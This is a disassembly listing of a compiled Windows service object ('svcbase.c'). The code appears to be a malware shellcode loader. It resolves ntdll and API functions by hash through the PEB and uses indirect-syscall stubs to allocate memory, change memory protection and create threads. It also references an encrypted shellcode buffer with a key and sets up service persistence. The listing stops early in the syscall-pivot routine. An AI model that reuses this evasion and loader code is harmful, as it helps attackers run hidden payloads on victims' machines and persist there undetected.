
27_svcbase_o_x64.bin:	file format coff-x86-64
architecture: x86_64
start address: 0x0000000000000000
Characteristics 0x4
	line numbers stripped

Time/Date               Thu Jan  1 08:00:00 1970

Sections:
Idx Name                            Size     VMA              Type
  0 .text                           00000040 0000000000000000 TEXT
  1 .data                           00000000 0000000000000000 DATA
  2 .bss                            00000000 0000000000000000 BSS
  3 .text$ServiceCtrlHandler        00000020 0000000000000000 TEXT
  4 .xdata$ServiceCtrlHandler       00000008 0000000000000000 DATA
  5 .pdata$ServiceCtrlHandler       0000000c 0000000000000000 DATA
  6 .text$task_memcpy               00000030 0000000000000000 TEXT
  7 .xdata$task_memcpy              00000004 0000000000000000 DATA
  8 .pdata$task_memcpy              0000000c 0000000000000000 DATA
  9 .text$task_memset               00000020 0000000000000000 TEXT
 10 .xdata$task_memset              00000004 0000000000000000 DATA
 11 .pdata$task_memset              0000000c 0000000000000000 DATA
 12 .text$findNtdllViaLdr           00000040 0000000000000000 TEXT
 13 .xdata$findNtdllViaLdr          00000004 0000000000000000 DATA
 14 .pdata$findNtdllViaLdr          0000000c 0000000000000000 DATA
 15 .text$updateHash                00000020 0000000000000000 TEXT
 16 .xdata$updateHash               00000004 0000000000000000 DATA
 17 .pdata$updateHash               0000000c 0000000000000000 DATA
 18 .text$finalizeHash              00000020 0000000000000000 TEXT
 19 .xdata$finalizeHash             00000004 0000000000000000 DATA
 20 .pdata$finalizeHash             0000000c 0000000000000000 DATA
 21 .text$returnCharHash            00000030 0000000000000000 TEXT
 22 .xdata$returnCharHash           00000008 0000000000000000 DATA
 23 .pdata$returnCharHash           0000000c 0000000000000000 DATA
 24 .text$findFunctionPtr_basic     00000080 0000000000000000 TEXT
 25 .xdata$findFunctionPtr_basic    00000010 0000000000000000 DATA
 26 .pdata$findFunctionPtr_basic    0000000c 0000000000000000 DATA
 27 .text$pivotSyscallJumps         00000070 0000000000000000 TEXT
 28 .xdata$pivotSyscallJumps        00000004 0000000000000000 DATA
 29 .pdata$pivotSyscallJumps        0000000c 0000000000000000 DATA
 30 .text$getSyscallAddr            00000030 0000000000000000 TEXT
 31 .xdata$getSyscallAddr           00000004 0000000000000000 DATA
 32 .pdata$getSyscallAddr           0000000c 0000000000000000 DATA
 33 .text$SvcMain                   00000270 0000000000000000 TEXT
 34 .xdata$SvcMain                  00000018 0000000000000000 DATA
 35 .pdata$SvcMain                  0000000c 0000000000000000 DATA
 36 .text$SetPersistence            000000d0 0000000000000000 TEXT
 37 .xdata$SetPersistence           0000000c 0000000000000000 DATA
 38 .pdata$SetPersistence           0000000c 0000000000000000 DATA
 39 .text$ServiceMain               00000140 0000000000000000 TEXT
 40 .xdata$ServiceMain              0000000c 0000000000000000 DATA
 41 .pdata$ServiceMain              0000000c 0000000000000000 DATA
 42 .text.startup.main              00000050 0000000000000000 TEXT
 43 .xdata.startup.main             00000008 0000000000000000 DATA
 44 .pdata.startup.main             0000000c 0000000000000000 DATA
 45 .data$css_ServiceStopEvent      00000010 0000000000000000 DATA
 46 .drectve                        0000003c 0000000000000000 DATA
 47 .rdata$zzz                      00000020 0000000000000000 DATA
 48 .rdata$.refptr.SERVICE_NAME     00000010 0000000000000000 DATA
 49 .rdata$.refptr.SERVICE_DESCR    00000010 0000000000000000 DATA
 50 .rdata$.refptr.KEY_BUFFER       00000010 0000000000000000 DATA
 51 .rdata$.refptr.SHELLCODE_BUFFER 00000010 0000000000000000 DATA
 52 .rdata$.refptr.SHELLCODE_SIZE   00000010 0000000000000000 DATA

SYMBOL TABLE:
[ 0](sec -2)(fl 0x00)(ty   0)(scl  67) (nx 1) 0x00000000 .file
AUX svcbase.c
[ 2](sec  1)(fl 0x00)(ty   0)(scl   6) (nx 0) 0x0000001e syscallArg7
[ 3](sec  1)(fl 0x00)(ty   0)(scl   6) (nx 0) 0x00000012 syscallArg6
[ 4](sec  1)(fl 0x00)(ty   0)(scl   6) (nx 0) 0x00000008 syscallArg4
[ 5](sec  1)(fl 0x00)(ty   0)(scl   6) (nx 0) 0x0000002a syscallArg12
[ 6](sec  4)(fl 0x00)(ty  20)(scl   2) (nx 1) 0x00000000 ServiceCtrlHandler
AUX Unknown
[ 8](sec  7)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 task_memcpy
[ 9](sec 10)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 task_memset
[10](sec 13)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 findNtdllViaLdr
[11](sec 16)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 updateHash
[12](sec 19)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 finalizeHash
[13](sec 22)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 returnCharHash
[14](sec 25)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 findFunctionPtr_basic
[15](sec 28)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 pivotSyscallJumps
[16](sec 31)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 getSyscallAddr
[17](sec 34)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 SvcMain
[18](sec 53)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$.refptr.SHELLCODE_SIZE
AUX scnlen 0x8 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 2
[20](sec 52)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$.refptr.SHELLCODE_BUFFER
AUX scnlen 0x8 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 2
[22](sec 51)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$.refptr.KEY_BUFFER
AUX scnlen 0x8 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 2
[24](sec 37)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 SetPersistence
[25](sec 50)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$.refptr.SERVICE_DESCR
AUX scnlen 0x8 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 2
[27](sec 49)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$.refptr.SERVICE_NAME
AUX scnlen 0x8 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 2
[29](sec 40)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 ServiceMain
[30](sec 43)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 main
[31](sec  1)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 WarCallNtAllocateVirtualMemory
[32](sec  1)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000002 WarCallNtProtectVirtualMemory
[33](sec  1)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000006 WarCallNtCreateThreadEx
[34](sec  1)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000004 WarCallNtWaitForSingleObject
[35](sec  1)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text
AUX scnlen 0x36 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[37](sec  2)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .data
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[39](sec  3)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .bss
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[41](sec  4)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$ServiceCtrlHandler
AUX scnlen 0x16 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 0
[43](sec  5)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$ServiceCtrlHandler
AUX scnlen 0x8 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[45](sec  6)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$ServiceCtrlHandler
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[47](sec  7)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$task_memcpy
AUX scnlen 0x24 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[49](sec  8)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$task_memcpy
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[51](sec  9)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$task_memcpy
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[53](sec 10)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$task_memset
AUX scnlen 0x18 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[55](sec 11)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$task_memset
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[57](sec 12)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$task_memset
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[59](sec 13)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$findNtdllViaLdr
AUX scnlen 0x34 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[61](sec 14)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$findNtdllViaLdr
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[63](sec 15)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$findNtdllViaLdr
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[65](sec 16)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$updateHash
AUX scnlen 0x18 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[67](sec 17)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$updateHash
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[69](sec 18)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$updateHash
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[71](sec 19)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$finalizeHash
AUX scnlen 0x17 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[73](sec 20)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$finalizeHash
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[75](sec 21)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$finalizeHash
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[77](sec 22)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$returnCharHash
AUX scnlen 0x29 nreloc 2 nlnno 0 checksum 0x0 assoc 0 comdat 0
[79](sec 23)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$returnCharHash
AUX scnlen 0x8 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[81](sec 24)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$returnCharHash
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[83](sec 25)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$findFunctionPtr_basic
AUX scnlen 0x72 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 0
[85](sec 26)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$findFunctionPtr_basic
AUX scnlen 0x10 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[87](sec 27)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$findFunctionPtr_basic
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[89](sec 28)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$pivotSyscallJumps
AUX scnlen 0x61 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[91](sec 29)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$pivotSyscallJumps
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[93](sec 30)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$pivotSyscallJumps
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[95](sec 31)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$getSyscallAddr
AUX scnlen 0x23 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[97](sec 32)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$getSyscallAddr
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[99](sec 33)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$getSyscallAddr
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[101](sec 34)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$SvcMain
AUX scnlen 0x26a nreloc 23 nlnno 0 checksum 0x0 assoc 0 comdat 0
[103](sec 35)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$SvcMain
AUX scnlen 0x18 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[105](sec 36)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$SvcMain
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[107](sec 37)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$SetPersistence
AUX scnlen 0xcb nreloc 7 nlnno 0 checksum 0x0 assoc 0 comdat 0
[109](sec 38)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$SetPersistence
AUX scnlen 0xc nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[111](sec 39)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$SetPersistence
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[113](sec 40)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$ServiceMain
AUX scnlen 0x137 nreloc 26 nlnno 0 checksum 0x0 assoc 0 comdat 0
[115](sec 41)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$ServiceMain
AUX scnlen 0xc nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[117](sec 42)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$ServiceMain
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[119](sec 43)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text.startup.main
AUX scnlen 0x4b nreloc 4 nlnno 0 checksum 0x0 assoc 0 comdat 0
[121](sec 44)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata.startup.main
AUX scnlen 0x8 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[123](sec 45)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata.startup.main
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[125](sec 46)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .data$css_ServiceStopEvent
AUX scnlen 0x8 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[127](sec 47)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .drectve
AUX scnlen 0x39 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[129](sec 48)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$zzz
AUX scnlen 0x1e nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[131](sec 53)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 .refptr.SHELLCODE_SIZE
[132](sec 52)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 .refptr.SHELLCODE_BUFFER
[133](sec 51)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 .refptr.KEY_BUFFER
[134](sec 50)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 .refptr.SERVICE_DESCR
[135](sec 49)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 .refptr.SERVICE_NAME
[136](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000008 statusHandle
[137](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x0000001c serviceStatus
[138](sec 46)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 css_ServiceStopEvent
[139](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_ExitProcess
[140](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_OpenSCManagerA
[141](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_OpenServiceA
[142](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_CloseServiceHandle
[143](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_ChangeServiceConfigA
[144](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_ChangeServiceConfig2A
[145](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_RegisterServiceCtrlHandlerA
[146](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_SetServiceStatus
[147](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_CreateEventA
[148](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_GetLastError
[149](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 __main
[150](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 __imp_StartServiceCtrlDispatcherA
[151](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 SERVICE_NAME
[152](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 SERVICE_DESCR
[153](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 KEY_BUFFER
[154](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 SHELLCODE_BUFFER
[155](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 SHELLCODE_SIZE

Disassembly of section .text:

0000000000000000 <WarCallNtAllocateVirtualMemory>:
       0: eb 1c                        	jmp	0x1e <syscallArg7>

0000000000000002 <WarCallNtProtectVirtualMemory>:
       2: eb 0e                        	jmp	0x12 <syscallArg6>

0000000000000004 <WarCallNtWaitForSingleObject>:
       4: eb 02                        	jmp	0x8 <syscallArg4>

0000000000000006 <WarCallNtCreateThreadEx>:
       6: eb 22                        	jmp	0x2a <syscallArg12>

0000000000000008 <syscallArg4>:
       8: 49 89 ca                     	movq	%rcx, %r10
       b: 4c 89 c8                     	movq	%r9, %rax
       e: ff 64 24 28                  	jmpq	*0x28(%rsp)

0000000000000012 <syscallArg6>:
      12: 49 89 ca                     	movq	%rcx, %r10
      15: 48 8b 44 24 30               	movq	0x30(%rsp), %rax
      1a: ff 64 24 38                  	jmpq	*0x38(%rsp)

000000000000001e <syscallArg7>:
      1e: 49 89 ca                     	movq	%rcx, %r10
      21: 48 8b 44 24 38               	movq	0x38(%rsp), %rax
      26: ff 64 24 40                  	jmpq	*0x40(%rsp)

000000000000002a <syscallArg12>:
      2a: 49 89 ca                     	movq	%rcx, %r10
      2d: 48 8b 44 24 60               	movq	0x60(%rsp), %rax
      32: ff 64 24 68                  	jmpq	*0x68(%rsp)
      36: 90                           	nop
      37: 90                           	nop
      38: 90                           	nop
      39: 90                           	nop
      3a: 90                           	nop
      3b: 90                           	nop
      3c: 90                           	nop
      3d: 90                           	nop
      3e: 90                           	nop
      3f: 90                           	nop

Disassembly of section .text$ServiceCtrlHandler:

0000000000000000 <ServiceCtrlHandler>:
       0: 48 83 ec 28                  	subq	$0x28, %rsp
       4: ff c9                        	decl	%ecx
       6: 75 09                        	jne	0x11 <ServiceCtrlHandler+0x11>
       8: 31 c9                        	xorl	%ecx, %ecx
       a: ff 15 00 00 00 00            	callq	*(%rip)                 # 0x10 <ServiceCtrlHandler+0x10>
		000000000000000c:  IMAGE_REL_AMD64_REL32	__imp_ExitProcess
      10: 90                           	nop
      11: 48 83 c4 28                  	addq	$0x28, %rsp
      15: c3                           	retq
      16: 90                           	nop
      17: 90                           	nop
      18: 90                           	nop
      19: 90                           	nop
      1a: 90                           	nop
      1b: 90                           	nop
      1c: 90                           	nop
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$task_memcpy:

0000000000000000 <task_memcpy>:
       0: 48 89 c8                     	movq	%rcx, %rax
       3: 48 85 c9                     	testq	%rcx, %rcx
       6: 74 19                        	je	0x21 <task_memcpy+0x21>
       8: 31 c9                        	xorl	%ecx, %ecx
       a: 48 85 d2                     	testq	%rdx, %rdx
       d: 74 12                        	je	0x21 <task_memcpy+0x21>
       f: 4c 39 c1                     	cmpq	%r8, %rcx
      12: 74 0f                        	je	0x23 <task_memcpy+0x23>
      14: 44 8a 0c 0a                  	movb	(%rdx,%rcx), %r9b
      18: 44 88 0c 08                  	movb	%r9b, (%rax,%rcx)
      1c: 48 ff c1                     	incq	%rcx
      1f: eb ee                        	jmp	0xf <task_memcpy+0xf>
      21: 31 c0                        	xorl	%eax, %eax
      23: c3                           	retq
      24: 90                           	nop
      25: 90                           	nop
      26: 90                           	nop
      27: 90                           	nop
      28: 90                           	nop
      29: 90                           	nop
      2a: 90                           	nop
      2b: 90                           	nop
      2c: 90                           	nop
      2d: 90                           	nop
      2e: 90                           	nop
      2f: 90                           	nop

Disassembly of section .text$task_memset:

0000000000000000 <task_memset>:
       0: 48 89 c8                     	movq	%rcx, %rax
       3: 31 c9                        	xorl	%ecx, %ecx
       5: 48 85 c0                     	testq	%rax, %rax
       8: 74 0d                        	je	0x17 <task_memset+0x17>
       a: 49 39 c8                     	cmpq	%rcx, %r8
       d: 74 08                        	je	0x17 <task_memset+0x17>
       f: 88 14 08                     	movb	%dl, (%rax,%rcx)
      12: 48 ff c1                     	incq	%rcx
      15: eb f3                        	jmp	0xa <task_memset+0xa>
      17: c3                           	retq
      18: 90                           	nop
      19: 90                           	nop
      1a: 90                           	nop
      1b: 90                           	nop
      1c: 90                           	nop
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$findNtdllViaLdr:

0000000000000000 <findNtdllViaLdr>:
       0: 65 48 8b 04 25 60 00 00 00   	movq	%gs:0x60, %rax
       9: 48 8b 40 18                  	movq	0x18(%rax), %rax
       d: 66 81 38 4d 5a               	cmpw	$0x5a4d, (%rax)         # imm = 0x5A4D
      12: 75 1a                        	jne	0x2e <findNtdllViaLdr+0x2e>
      14: 48 63 50 3c                  	movslq	0x3c(%rax), %rdx
      18: 48 8d 4a c0                  	leaq	-0x40(%rdx), %rcx
      1c: 48 81 f9 bf 03 00 00         	cmpq	$0x3bf, %rcx            # imm = 0x3BF
      23: 77 09                        	ja	0x2e <findNtdllViaLdr+0x2e>
      25: 81 3c 10 50 45 00 00         	cmpl	$0x4550, (%rax,%rdx)    # imm = 0x4550
      2c: 74 05                        	je	0x33 <findNtdllViaLdr+0x33>
      2e: 48 ff c8                     	decq	%rax
      31: eb da                        	jmp	0xd <findNtdllViaLdr+0xd>
      33: c3                           	retq
      34: 90                           	nop
      35: 90                           	nop
      36: 90                           	nop
      37: 90                           	nop
      38: 90                           	nop
      39: 90                           	nop
      3a: 90                           	nop
      3b: 90                           	nop
      3c: 90                           	nop
      3d: 90                           	nop
      3e: 90                           	nop
      3f: 90                           	nop

Disassembly of section .text$updateHash:

0000000000000000 <updateHash>:
       0: 41 89 c8                     	movl	%ecx, %r8d
       3: 0f be ca                     	movsbl	%dl, %ecx
       6: 44 01 c1                     	addl	%r8d, %ecx
       9: 89 c8                        	movl	%ecx, %eax
       b: c1 e8 08                     	shrl	$0x8, %eax
       e: 01 c8                        	addl	%ecx, %eax
      10: 89 c1                        	movl	%eax, %ecx
      12: c1 e1 07                     	shll	$0x7, %ecx
      15: 31 c8                        	xorl	%ecx, %eax
      17: c3                           	retq
      18: 90                           	nop
      19: 90                           	nop
      1a: 90                           	nop
      1b: 90                           	nop
      1c: 90                           	nop
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$finalizeHash:

0000000000000000 <finalizeHash>:
       0: 89 c8                        	movl	%ecx, %eax
       2: 83 f0 09                     	xorl	$0x9, %eax
       5: 8d 14 08                     	leal	(%rax,%rcx), %edx
       8: 89 d0                        	movl	%edx, %eax
       a: c1 e0 0d                     	shll	$0xd, %eax
       d: 31 d0                        	xorl	%edx, %eax
       f: 89 c2                        	movl	%eax, %edx
      11: c1 ea 13                     	shrl	$0x13, %edx
      14: 01 d0                        	addl	%edx, %eax
      16: c3                           	retq
      17: 90                           	nop
      18: 90                           	nop
      19: 90                           	nop
      1a: 90                           	nop
      1b: 90                           	nop
      1c: 90                           	nop
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$returnCharHash:

0000000000000000 <returnCharHash>:
       0: 48 83 ec 28                  	subq	$0x28, %rsp
       4: 49 89 c9                     	movq	%rcx, %r9
       7: b9 10 00 00 00               	movl	$0x10, %ecx
       c: 41 0f be 11                  	movsbl	(%r9), %edx
      10: 84 d2                        	testb	%dl, %dl
      12: 74 0c                        	je	0x20 <returnCharHash+0x20>
      14: 49 ff c1                     	incq	%r9
      17: e8 00 00 00 00               	callq	0x1c <returnCharHash+0x1c>
		0000000000000018:  IMAGE_REL_AMD64_REL32	.text$updateHash
      1c: 89 c1                        	movl	%eax, %ecx
      1e: eb ec                        	jmp	0xc <returnCharHash+0xc>
      20: 48 83 c4 28                  	addq	$0x28, %rsp
      24: e9 00 00 00 00               	jmp	0x29 <returnCharHash+0x29>
		0000000000000025:  IMAGE_REL_AMD64_REL32	.text$finalizeHash
      29: 90                           	nop
      2a: 90                           	nop
      2b: 90                           	nop
      2c: 90                           	nop
      2d: 90                           	nop
      2e: 90                           	nop
      2f: 90                           	nop

Disassembly of section .text$findFunctionPtr_basic:

0000000000000000 <findFunctionPtr_basic>:
       0: 55                           	pushq	%rbp
       1: 57                           	pushq	%rdi
       2: 56                           	pushq	%rsi
       3: 53                           	pushq	%rbx
       4: 48 83 ec 28                  	subq	$0x28, %rsp
       8: 45 31 db                     	xorl	%r11d, %r11d
       b: 48 63 42 3c                  	movslq	0x3c(%rdx), %rax
       f: 8b 9c 10 88 00 00 00         	movl	0x88(%rax,%rdx), %ebx
      16: 48 01 d3                     	addq	%rdx, %rbx
      19: 48 89 cf                     	movq	%rcx, %rdi
      1c: 49 89 d2                     	movq	%rdx, %r10
      1f: 8b 73 20                     	movl	0x20(%rbx), %esi
      22: 8b 6b 18                     	movl	0x18(%rbx), %ebp
      25: 48 01 d6                     	addq	%rdx, %rsi
      28: 44 39 dd                     	cmpl	%r11d, %ebp
      2b: 76 3a                        	jbe	0x67 <findFunctionPtr_basic+0x67>
      2d: 42 8b 0c 9e                  	movl	(%rsi,%r11,4), %ecx
      31: 4c 01 d1                     	addq	%r10, %rcx
      34: e8 00 00 00 00               	callq	0x39 <findFunctionPtr_basic+0x39>
		0000000000000035:  IMAGE_REL_AMD64_REL32	.text$returnCharHash
      39: 41 89 c0                     	movl	%eax, %r8d
      3c: 49 8d 43 01                  	leaq	0x1(%r11), %rax
      40: 41 39 f8                     	cmpl	%edi, %r8d
      43: 75 1d                        	jne	0x62 <findFunctionPtr_basic+0x62>
      45: 8b 53 24                     	movl	0x24(%rbx), %edx
      48: 4d 01 db                     	addq	%r11, %r11
      4b: 8b 43 1c                     	movl	0x1c(%rbx), %eax
      4e: 4d 01 d3                     	addq	%r10, %r11
      51: 41 0f b7 14 13               	movzwl	(%r11,%rdx), %edx
      56: 49 8d 14 92                  	leaq	(%r10,%rdx,4), %rdx
      5a: 8b 04 02                     	movl	(%rdx,%rax), %eax
      5d: 4c 01 d0                     	addq	%r10, %rax
      60: eb 07                        	jmp	0x69 <findFunctionPtr_basic+0x69>
      62: 49 89 c3                     	movq	%rax, %r11
      65: eb c1                        	jmp	0x28 <findFunctionPtr_basic+0x28>
      67: 31 c0                        	xorl	%eax, %eax
      69: 48 83 c4 28                  	addq	$0x28, %rsp
      6d: 5b                           	popq	%rbx
      6e: 5e                           	popq	%rsi
      6f: 5f                           	popq	%rdi
      70: 5d                           	popq	%rbp
      71: c3                           	retq
      72: 90                           	nop
      73: 90                           	nop
      74: 90                           	nop
      75: 90                           	nop
      76: 90                           	nop
      77: 90                           	nop
      78: 90                           	nop
      79: 90                           	nop
      7a: 90                           	nop
      7b: 90                           	nop
      7c: 90                           	nop
      7d: 90                           	nop
      7e: 90                           	nop
      7f: 90                           	nop

Disassembly of section .text$pivotSyscallJumps:

0000000000000000 <pivotSyscallJumps>:
       0: 80 79 ff cc                  	cmpb	$-0x34, -0x1(%rcx)
